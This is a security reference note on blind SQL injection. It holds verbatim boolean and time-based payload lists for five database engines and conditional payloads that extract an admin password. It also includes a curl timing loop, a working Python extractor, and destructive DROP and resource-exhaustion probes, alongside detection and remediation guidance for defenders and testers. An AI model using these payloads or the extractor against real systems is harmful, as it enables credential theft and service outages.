# SQLi Blind Payloads

Blind SQL injection extracts data one bit at a time from an application that returns neither query output nor error text, using a difference in the response — its content or its latency — as a single-bit oracle, and this note collects the boolean and time-based payloads for MySQL, PostgreSQL, Microsoft SQL Server, Oracle and SQLite.

> [!warning] Authorized use only
> These payloads deliberately make the database sleep or burn CPU. A time-based scan against a production system holds a connection (and on MSSQL a transaction) open for the whole delay, and a wide character-by-character extraction issues thousands of requests. Run them only against systems you own or have explicit written authorization to test, and agree the delay length and request rate with the system owner beforehand.

---

## Overview

Blind SQLi covers two oracles that differ only in what carries the answer bit:

- **Boolean-based.** The injected condition changes the *content* of the response — a record is found or not found, a "welcome" banner appears or does not, the response length changes. One request yields one bit.
- **Time-based.** The injected condition makes the database sleep when true and return instantly when false. The bit is carried by *latency*, so it works even when the response body is byte-for-byte identical. It is slower and noisier, and vulnerable to false positives from network jitter.

Always try boolean first. It is one to two orders of magnitude faster, does not consume server resources, and is far harder to mistake for network noise. Fall back to time-based only when no content difference can be found — that includes the common case where the injectable statement is an `INSERT`, `UPDATE` or `DELETE` whose result the user never sees.

A third case, out-of-band, applies when neither oracle works because the response is fully asynchronous; see [[Out-of-Band-SQL-Injection-(OOB-SQLi)]].

---

## How It Works

### The bit extraction loop

Every blind technique reduces to the same shape. Pick a target expression, ask a yes/no question about one character of it, and repeat:

```sql
' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='admin')='a'--
```

Comparing against each candidate character is up to 95 requests per character. **Binary search on the ordinal is always better** — 7 requests per ASCII character regardless of alphabet:

```sql
' AND ASCII(SUBSTRING((SELECT password FROM users WHERE username='admin'),1,1))>64--
' AND ASCII(SUBSTRING((SELECT password FROM users WHERE username='admin'),1,1))>96--
' AND ASCII(SUBSTRING((SELECT password FROM users WHERE username='admin'),1,1))>112--
```

Faster still is bit-by-bit extraction, which is exactly 7 or 8 requests and parallelizes perfectly because each bit is independent:

```sql
' AND (ASCII(SUBSTRING((SELECT password FROM users WHERE username='admin'),1,1)) >> 6) & 1 = 1--
```

### The substring and length primitives per DBMS

The loop is identical across engines; only the function names change.

| Operation | MySQL / MariaDB | PostgreSQL | MSSQL | Oracle | SQLite |
| --- | --- | --- | --- | --- | --- |
| Substring | `SUBSTRING(s,1,1)` or `MID(s,1,1)` | `substr(s,1,1)` | `SUBSTRING(s,1,1)` | `SUBSTR(s,1,1)` | `substr(s,1,1)` |
| Char → ordinal | `ASCII(c)` / `ORD(c)` | `ascii(c)` | `ASCII(c)` / `UNICODE(c)` | `ASCII(c)` | `unicode(c)` |
| Ordinal → char | `CHAR(65)` | `chr(65)` | `CHAR(65)` | `CHR(65)` | `char(65)` |
| Length | `LENGTH(s)` / `CHAR_LENGTH(s)` | `length(s)` | `LEN(s)` | `LENGTH(s)` | `length(s)` |
| Conditional | `IF(cond,a,b)` | `CASE WHEN cond THEN a ELSE b END` | `CASE WHEN … END` / `IIF()` | `CASE WHEN … END` | `CASE WHEN … END` / `iif()` |
| Constant select | *(no FROM needed)* | *(no FROM needed)* | *(no FROM needed)* | `… FROM DUAL` | *(no FROM needed)* |

`CASE WHEN … THEN … ELSE … END` is the portable conditional and works everywhere; prefer it in payloads you want to reuse across engines.

### The per-DBMS delay functions

This is the table that makes a copy-pasted time payload work or fail. Every entry below is from vendor documentation cited in **References**.

| DBMS | Delay primitive | Notes |
| --- | --- | --- |
| MySQL / MariaDB | `SLEEP(5)` | Returns `0` on normal completion. Cannot be used directly in some `WHERE` positions without wrapping — hence the `(SELECT * FROM (SELECT(SLEEP(5)))a)` idiom below. |
| MySQL / MariaDB | `BENCHMARK(1000000,MD5('A'))` | Always returns `0`; executes the expression exactly `count` times. Burns CPU rather than sleeping, so it works where `SLEEP` is filtered, but the delay is load-dependent and must be calibrated. |
| PostgreSQL | `pg_sleep(5)` | Returns `void`. Also `pg_sleep_for(interval)` and `pg_sleep_until(timestamptz)`. Effective resolution is platform-specific, commonly 0.01 s. |
| MSSQL | `WAITFOR DELAY '0:0:5'` | A *statement*, not a function — it cannot go inside a `SELECT` list or a `WHERE` clause. It needs statement stacking (`;`) or an `IF`. Maximum delay is 24 hours. The transaction stays open for the whole wait. |
| Oracle 18c+ | `DBMS_SESSION.SLEEP(5)` | Introduced in Oracle Database 18c specifically so a sleep would not require `DBMS_LOCK` rights; `DBMS_SESSION` is granted to `PUBLIC` by default. |
| Oracle (older) | `DBMS_LOCK.SLEEP(5)` | Deprecated in 18c but retained for compatibility. **Not** executable by default — needs an explicit grant, which is why it so often fails on a real target. |
| Oracle (no grant) | `DBMS_PIPE.RECEIVE_MESSAGE('a',5)` | A function, so it can be embedded in a `SELECT`; blocks for the timeout. Execute permission is more commonly available than `DBMS_LOCK`. |
| SQLite | *(none)* | SQLite has no sleep function. Delay is produced by forcing expensive work, e.g. `randomblob(500000000/2)`. Highly hardware-dependent. |

> [!important] `SLEEP()` in a boolean position
> On MySQL, `AND SLEEP(5)` evaluates `SLEEP` for every row the query considers, so a five-second sleep on a thousand-row scan is a 5000-second query. Always gate it: `AND IF(<condition>,SLEEP(5),0)` combined with a `WHERE` clause that matches one row, or wrap it in a derived table as the payload list does.

---

## Finding It

### First-touch boolean pairs

The whole point of these is that they come in true/false couples. Send both and diff the responses. If the pair differs, you have a boolean oracle. Moved verbatim from the original payload list:

```sql
 OR 1=1
 OR 1=0
 OR x=x
 OR x=y
 OR 1=1#
 OR 1=0#
 OR x=x#
 OR x=y#
 OR 1=1--
 OR 1=0--
 OR x=x--
 OR x=y--
 OR 3409=3409 AND ('pytW' LIKE 'pytW
 OR 3409=3409 AND ('pytW' LIKE 'pytY
 HAVING 1=1
 HAVING 1=0
 HAVING 1=1#
 HAVING 1=0#
 HAVING 1=1--
 HAVING 1=0--
 AND 1=1
 AND 1=0
 AND 1=1--
 AND 1=0--
 AND 1=1#
 AND 1=0#
 AND 1=1 AND '%'='
 AND 1=0 AND '%'='
 AND 1083=1083 AND (1427=1427
 AND 7506=9091 AND (5913=5913
 AND 1083=1083 AND ('1427=1427
 AND 7506=9091 AND ('5913=5913
 AND 7300=7300 AND 'pKlZ'='pKlZ
 AND 7300=7300 AND 'pKlZ'='pKlY
 AND 7300=7300 AND ('pKlZ'='pKlZ
 AND 7300=7300 AND ('pKlZ'='pKlY
 AS INJECTX WHERE 1=1 AND 1=1
 AS INJECTX WHERE 1=1 AND 1=0
 AS INJECTX WHERE 1=1 AND 1=1#
 AS INJECTX WHERE 1=1 AND 1=0#
 AS INJECTX WHERE 1=1 AND 1=1--
 AS INJECTX WHERE 1=1 AND 1=0--
 WHERE 1=1 AND 1=1
 WHERE 1=1 AND 1=0
 WHERE 1=1 AND 1=1#
 WHERE 1=1 AND 1=0#
 WHERE 1=1 AND 1=1--
 WHERE 1=1 AND 1=0--
```

Two design details worth understanding rather than copying:

- The unquoted trailing forms (`AND 7300=7300 AND 'pKlZ'='pKlZ`) end with a **dangling open quote**. That is intentional: the application's own closing quote finishes the literal, so the payload needs no comment terminator at all. This is the trick that keeps working when `--` and `#` are filtered.
- `AND 1083=1083` versus `AND 7506=9091` is the same true/false pair using random-looking numbers so the two requests differ in length by zero characters, keeping a response-length diff clean.

And the terminator-free wildcard pair, useful when the parameter is interpolated into a `LIKE`:

```sql
%' AND 8310=8310 AND '%'='
%' AND 8310=8311 AND '%'='
```

Plus the `RLIKE` and `IF` structural probes from the same list:

```sql
 RLIKE (SELECT (CASE WHEN (4346=4346) THEN 0x61646d696e ELSE 0x28 END)) AND 'Txws'='
 RLIKE (SELECT (CASE WHEN (4346=4347) THEN 0x61646d696e ELSE 0x28 END)) AND 'Txws'='
IF(7423=7424) SELECT 7423 ELSE DROP FUNCTION xcjl--
IF(7423=7423) SELECT 7423 ELSE DROP FUNCTION xcjl--
```

> [!caution] Read what you send
> `IF(7423=7424) SELECT 7423 ELSE DROP FUNCTION xcjl--` contains a `DROP`. On MySQL this is a MySQL-8-style `IF` statement that is only valid inside a stored program, so in a `WHERE` clause it is a syntax error and the `DROP` never runs — which is exactly why it works as a probe. But it is a **destructive statement in a scanner wordlist**, and if the injection point is a stacked-query context on an engine that accepts it, the branch could execute. Do not run this one on a system you are not prepared to restore. Prefer the `1=1` / `1=0` pairs.

### Confirming a time oracle

Send the false variant first and record the baseline, then the true variant, then the false variant again. Three requests, and the sandwich rules out a transient slowdown:

```bash
for p in "1' AND IF(1=2,SLEEP(5),0)-- " "1' AND IF(1=1,SLEEP(5),0)-- " "1' AND IF(1=2,SLEEP(5),0)-- "; do
  curl -s -o /dev/null -w '%{time_total}\n' \
    --get --data-urlencode "id=$p" https://target.example/item
done
```

A vulnerable target prints roughly `0.08`, `5.09`, `0.08`.

---

## Exploitation

### The complete time-based payload set

Moved verbatim from the original list — the wapiti-derived set covers every common quote and bracket context on MySQL, MSSQL, PostgreSQL and SQLite:

```sql
# from wapiti
sleep(5)#
1 or sleep(5)#
" or sleep(5)#
' or sleep(5)#
" or sleep(5)="
' or sleep(5)='
1) or sleep(5)#
") or sleep(5)="
') or sleep(5)='
1)) or sleep(5)#
")) or sleep(5)="
')) or sleep(5)='
;waitfor delay '0:0:5'--
);waitfor delay '0:0:5'--
';waitfor delay '0:0:5'--
";waitfor delay '0:0:5'--
');waitfor delay '0:0:5'--
");waitfor delay '0:0:5'--
));waitfor delay '0:0:5'--
'));waitfor delay '0:0:5'--
"));waitfor delay '0:0:5'--
benchmark(10000000,MD5(1))#
1 or benchmark(10000000,MD5(1))#
" or benchmark(10000000,MD5(1))#
' or benchmark(10000000,MD5(1))#
2) or benchmark(10000000,MD5(1))#
") or benchmark(10000000,MD5(1))#
') or benchmark(10000000,MD5(1))#
1)) or benchmark(10000000,MD5(1))#
")) or benchmark(10000000,MD5(1))#
')) or benchmark(10000000,MD5(1))#
pg_sleep(5)--
1 or pg_sleep(5)--
" or pg_sleep(5)--
' or pg_sleep(5)--
3) or pg_sleep(5)--
") or pg_sleep(5)--
') or pg_sleep(5)--
1)) or pg_sleep(5)--
")) or pg_sleep(5)--
')) or pg_sleep(5)--
AND (SELECT * FROM (SELECT(SLEEP(5)))bAKL) AND 'vRxe'='vRxe
AND (SELECT * FROM (SELECT(SLEEP(5)))YjoC) AND '%'='
AND (SELECT * FROM (SELECT(SLEEP(5)))nQIP)
AND (SELECT * FROM (SELECT(SLEEP(5)))nQIP)--
AND (SELECT * FROM (SELECT(SLEEP(5)))nQIP)#
SLEEP(5)#
SLEEP(5)--
SLEEP(5)="
SLEEP(5)='
or SLEEP(5)
or SLEEP(5)#
or SLEEP(5)--
or SLEEP(5)="
or SLEEP(5)='
waitfor delay '00:00:05'
waitfor delay '00:00:05'--
waitfor delay '00:00:05'#
benchmark(50000000,MD5(1))
benchmark(50000000,MD5(1))--
benchmark(50000000,MD5(1))#
or benchmark(50000000,MD5(1))
or benchmark(50000000,MD5(1))--
or benchmark(50000000,MD5(1))#
pg_SLEEP(5)
pg_SLEEP(5)--
pg_SLEEP(5)#
or pg_SLEEP(5)
or pg_SLEEP(5)--
or pg_SLEEP(5)#
'\"
AnD SLEEP(5)
AnD SLEEP(5)--
AnD SLEEP(5)#
&&SLEEP(5)
&&SLEEP(5)--
&&SLEEP(5)#
' AnD SLEEP(5) ANd '1
'&&SLEEP(5)&&'1
ORDER BY SLEEP(5)
ORDER BY SLEEP(5)--
ORDER BY SLEEP(5)#
(SELECT * FROM (SELECT(SLEEP(5)))ecMj)
(SELECT * FROM (SELECT(SLEEP(5)))ecMj)#
(SELECT * FROM (SELECT(SLEEP(5)))ecMj)--
+benchmark(3200,SHA1(1))+'
+ SLEEP(10) + '
RANDOMBLOB(500000000/2)
AND 2947=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2))))
OR 2947=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2))))
RANDOMBLOB(1000000000/2)
AND 2947=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(1000000000/2))))
OR 2947=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(1000000000/2))))
SLEEP(1)/*' or SLEEP(1) or '" or SLEEP(1) or "*/
```

And the short set from the top of the original file:

```sql
Time-Based:
,(select * from (select(sleep(10)))a)
%2c(select%20*%20from%20(select(sleep(10)))a)
';WAITFOR DELAY '0:0:30'--
```

Reading this list as engineering rather than as a wordlist:

- `AnD SLEEP(5)` and `pg_SLEEP(5)` are **case-mixed on purpose** — they are early WAF-evasion attempts, covered properly in [[SQLi-WAF-Bypass-Payloads]].
- `(SELECT * FROM (SELECT(SLEEP(5)))nQIP)` wraps the sleep in a derived table with a random alias. MySQL requires every derived table to be aliased, and the random alias avoids collisions; the wrapper makes the sleep usable in positions where a bare `SLEEP()` would be rejected.
- `&&SLEEP(5)` uses MySQL's `&&` synonym for `AND`, useful when the literal word `AND` is filtered.
- `RANDOMBLOB(500000000/2)` and `LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(…))))` are the **SQLite** entries. SQLite has no sleep, so the delay comes from allocating and hex-encoding a 250 MB blob. Note this is a genuine memory-pressure operation, not a sleep — on a small container it can OOM the process. Treat it as the last resort it is.
- `SLEEP(1)/*' or SLEEP(1) or '" or SLEEP(1) or "*/` is a polyglot: it fires in an unquoted, single-quoted or double-quoted context from one string.
- `+benchmark(3200,SHA1(1))+'` relies on `+` being addition in MySQL, so the benchmark's return value of `0` is added to the surrounding expression harmlessly.

### Conditional time payloads that actually carry a bit

The list above only *detects*. To extract, gate the delay on a condition:

```sql
-- MySQL
1' AND IF(ASCII(SUBSTRING((SELECT password FROM users WHERE username='admin'),1,1))>109,SLEEP(3),0)-- 

-- PostgreSQL
1' AND (SELECT CASE WHEN (ascii(substr((SELECT passwd FROM users WHERE uname='admin'),1,1))>109) THEN pg_sleep(3) ELSE pg_sleep(0) END)IS NOT NULL-- 

-- MSSQL (stacked; WAITFOR is a statement)
1'; IF (ASCII(SUBSTRING((SELECT TOP 1 password FROM users WHERE username='admin'),1,1))>109) WAITFOR DELAY '0:0:3'-- 

-- Oracle 18c+
1' AND (SELECT CASE WHEN (ASCII(SUBSTR((SELECT password FROM users WHERE username='admin'),1,1))>109) THEN DBMS_SESSION.SLEEP(3) ELSE 0 END FROM DUAL) IS NOT NULL-- 

-- Oracle without DBMS_LOCK/DBMS_SESSION grants
1' AND 1=(CASE WHEN (ASCII(SUBSTR(user,1,1))>77) THEN DBMS_PIPE.RECEIVE_MESSAGE('a',3) ELSE 1 END)-- 
```

### A working extractor

sqlmap automates this, but sqlmap is **not installed in this environment**; the reference implementation below is what it does, in 30 lines, and it is worth writing once by hand before ever trusting a tool's output. Uses `python3` and `requests`, both available here.

```python
#!/usr/bin/env python3
"""Boolean-blind extractor. Authorized testing only."""
import requests, sys

URL   = "https://target.example/item"
TRUE  = "Product found"          # marker present only when the condition is TRUE
EXPR  = "(SELECT password FROM users WHERE username='admin')"
S     = requests.Session()

def oracle(condition: str) -> bool:
    payload = f"1' AND {condition}-- "
    r = S.get(URL, params={"id": payload}, timeout=15)
    return TRUE in r.text

def length() -> int:
    lo, hi = 0, 128
    while lo < hi:
        mid = (lo + hi) // 2
        if oracle(f"LENGTH({EXPR})>{mid}"):
            lo = mid + 1
        else:
            hi = mid
    return lo

def char_at(i: int) -> str:
    lo, hi = 31, 127
    while lo < hi:
        mid = (lo + hi) // 2
        if oracle(f"ASCII(SUBSTRING({EXPR},{i},1))>{mid}"):
            lo = mid + 1
        else:
            hi = mid
    return chr(lo)

n = length()
print(f"[+] length = {n}", file=sys.stderr)
print("".join(char_at(i) for i in range(1, n + 1)))
```

Swap `oracle()` for a latency comparison to convert it to time-based:

```python
def oracle(condition: str) -> bool:
    payload = f"1' AND IF({condition},SLEEP(3),0)-- "
    r = S.get(URL, params={"id": payload}, timeout=30)
    return r.elapsed.total_seconds() > 2.0
```

Calibrate the 2.0-second threshold against the observed baseline plus three standard deviations, and re-test any positive twice — a single slow request is not a bit.

---

## Impact

| Aspect | Detail |
| --- | --- |
| Confidentiality | Complete, if slow. Any value the database user can `SELECT` is recoverable one bit at a time; the only cost is requests. |
| Integrity | Blind *detection* payloads only read, but a parameter that reaches the parser can usually also reach `UPDATE`/`DELETE` — and the `DROP FUNCTION` probe above shows how easily a destructive statement rides along in a wordlist. |
| Availability | Direct. `SLEEP` and `WAITFOR` hold a connection from a finite pool for the duration; a few hundred concurrent five-second delays exhaust the pool and take the application down. `BENCHMARK(50000000,…)` and `RANDOMBLOB(1000000000/2)` are outright resource attacks. |
| Rate | Boolean binary search is ~7 requests per character; time-based is the same count multiplied by the delay. A 32-character hash is ~224 requests, or ~11 minutes at a 3-second delay. |
| Stealth | Boolean-blind is the quietest SQLi family — no errors, no unusual output, just a lot of requests. Volume, not content, is the giveaway. |

---

## Detection

**Rate and repetition, not signatures.** Blind extraction is defined by *many near-identical requests to one endpoint with one parameter varying slightly*. That pattern is detectable without decoding a single payload:

```bash
awk -F'"' '{print $2}' access.log \
  | sed -E 's/[0-9]+/N/g' \
  | sort | uniq -c | sort -rn | head -20
```

A single normalized request template with a count in the thousands from one session is the signal.

**Latency outliers in the database.** A time-based attack leaves a distinctive footprint on the server side that no encoding hides:

- MySQL: enable the slow query log with `long_query_time = 2` and alert on any statement from the application user whose text contains `SLEEP` or `BENCHMARK`. Also watch `SHOW PROCESSLIST` for a `User sleep` state.
  ```sql
  SELECT id, user, host, time, state, LEFT(info,120)
  FROM information_schema.processlist
  WHERE state = 'User sleep' OR info LIKE '%SLEEP(%';
  ```
- PostgreSQL: `log_min_duration_statement = 2000`, then alert on `pg_sleep` appearing in `pg_stat_activity.query`.
- MSSQL: `sys.dm_exec_requests` with `wait_type = 'WAITFOR'` from an application login is almost never legitimate.
  ```sql
  SELECT r.session_id, r.wait_type, r.wait_time, t.text
  FROM sys.dm_exec_requests AS r
  CROSS APPLY sys.dm_exec_sql_text(r.sql_handle) AS t
  WHERE r.wait_type = 'WAITFOR';
  ```
- Oracle: audit executions of `DBMS_SESSION.SLEEP`, `DBMS_LOCK.SLEEP` and `DBMS_PIPE.RECEIVE_MESSAGE` by the application schema.

**Application-side timing.** Instrument per-endpoint response-time percentiles. A time-based attack moves the p99 for one endpoint while leaving p50 flat — a far more specific alert than an average.

**Content-diff canaries.** For boolean-blind, log a hash of the response body per (endpoint, user). An extraction run produces a long alternating sequence of exactly two hashes. That alternation is close to a unique signature and is trivially cheap to compute.

**Connection-pool alarms.** Alert when pool utilization or checkout wait time spikes; this catches the availability side of a time-based scan before the outage.

---

## Remediation

**Parameterize.** As with every SQLi family, the fix is that user input never becomes SQL syntax:

```python
# Vulnerable
cur.execute("SELECT id, title FROM items WHERE id = " + request.args["id"])

# Fixed — psycopg, server-side parameter binding
cur.execute("SELECT id, title FROM items WHERE id = %s", (request.args["id"],))
```

Note that `%s` here is psycopg's placeholder, not Python string formatting — passing the tuple as the second argument is what makes it safe. `cur.execute("… %s" % value)` is still vulnerable.

**Validate type before it reaches the query.** A numeric route parameter that is parsed with `int()` (and rejected on failure) cannot carry `AND SLEEP(5)` no matter what the query builder does. This is defence in depth, not a substitute for binding.

**Remove or restrict the delay primitives.** Where the application does not need them:

- Oracle: do **not** grant `EXECUTE` on `DBMS_LOCK` or `DBMS_PIPE` to application schemas. `DBMS_SESSION` is `PUBLIC` by default and cannot practically be revoked, so treat Oracle time-based as always available.
- MSSQL: run the application under a login with no need for stacked statements, and use a driver/ORM configuration that does not allow multiple statements per command.
- MySQL: `max_execution_time` (in milliseconds, `SELECT` statements only) caps how long a single query may run and blunts long `SLEEP`/`BENCHMARK` payloads:
  ```sql
  SET GLOBAL max_execution_time = 3000;
  ```
- PostgreSQL: `statement_timeout` does the same, and applies to all statement types:
  ```sql
  ALTER ROLE webapp SET statement_timeout = '3s';
  ```

A statement timeout is genuinely useful here — it does not stop the injection, but it caps the delay, which both limits the availability impact and makes the timing oracle much noisier for the attacker.

**Cap connection lifetime and pool size deliberately.** A bounded pool with a short checkout timeout turns a time-based attack from an outage into a burst of logged pool-exhaustion errors, which is a detection signal.

**Constant-time responses do not help.** Padding responses to a uniform length defeats a naive length-diff but not a content diff, and does nothing against time-based. Do not treat it as a control.

**Do not suppress the difference; remove the injection.** The instinct to "make the true and false responses identical" is the wrong fix — it leaves the vulnerability and merely pushes the attacker to the time oracle.

---

## References

- MySQL 8.4 Reference Manual — [Miscellaneous Functions](https://dev.mysql.com/doc/refman/8.4/en/miscellaneous-functions.html) for `SLEEP()`, and [Information Functions](https://dev.mysql.com/doc/refman/8.4/en/information-functions.html) for `BENCHMARK()` (returns `0`, executes the expression exactly `count` times).
- MySQL 8.4 Reference Manual — [Server System Variables: `max_execution_time`](https://dev.mysql.com/doc/refman/8.4/en/server-system-variables.html#sysvar_max_execution_time).
- PostgreSQL Documentation — [Date/Time Functions and Operators](https://www.postgresql.org/docs/current/functions-datetime.html): `pg_sleep(double precision)`, `pg_sleep_for(interval)`, `pg_sleep_until(timestamptz)`; effective resolution is platform-specific.
- Microsoft Learn — [WAITFOR (Transact-SQL)](https://learn.microsoft.com/en-us/sql/t-sql/language-elements/waitfor-transact-sql): `WAITFOR DELAY 'time_to_pass'`, maximum 24 hours, blocks the batch and holds the transaction.
- Oracle Database PL/SQL Packages and Types Reference — [DBMS_SESSION.SLEEP](https://docs.oracle.com/en/database/oracle/oracle-database/19/arpls/DBMS_SESSION.html). The `SLEEP` procedure was added to `DBMS_SESSION` and deprecated from `DBMS_LOCK` in Oracle Database 18c; `DBMS_SESSION` is granted to `PUBLIC` by default.
- SQLite — [Core Functions](https://www.sqlite.org/lang_corefunc.html) for `randomblob()`, `hex()`, `substr()`, `unicode()`. SQLite provides no sleep function.
- OWASP Web Security Testing Guide — [WSTG-INPV-05: Testing for SQL Injection](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection).
- sqlmap documentation — [Usage wiki](https://github.com/sqlmapproject/sqlmap/wiki/Usage) describes `--technique=B` (boolean) and `--technique=T` (time) and the `--time-sec` threshold. **sqlmap is not installed in this environment**; the behaviour described here is from its documentation, not from a local run.

---

## Related
- [[SQL-Injection-Payload-List]] — the parent payload hub this note was split out of, and the index to the other three payload notes.
- [[SQLi-Union-Payloads]] — the faster path when output *is* reflected; try union before falling back to a one-bit oracle.
- [[SQLi-DBMS-Fingerprinting]] — identify the engine first, because the delay function is the single most engine-specific part of any payload.
- [[SQLi-WAF-Bypass-Payloads]] — obfuscation for the `SLEEP`, `WAITFOR` and `BENCHMARK` keywords, which every ruleset blocks.
- [[Boolean-based-Blind-SQL-Injection]] — the guided MySQL lab for the content oracle, against the course's vulnerable PHP pages.
- [[Time-based-Blind-SQL-Injection]] — the guided MySQL lab for the latency oracle, GET and POST variants.
- [[SQL-Commands-Used-in-Blind-SQL-Injection]] — the MySQL function reference the lab notes build on.
- [[Out-of-Band-SQL-Injection-(OOB-SQLi)]] — the fallback when neither content nor timing gives an oracle.
- [[Ghauri]] — a blind-SQLi automation tool covered elsewhere in this folder.
- [[SQL-Injection(SQLi)]] — parent concept note defining the vulnerability class.
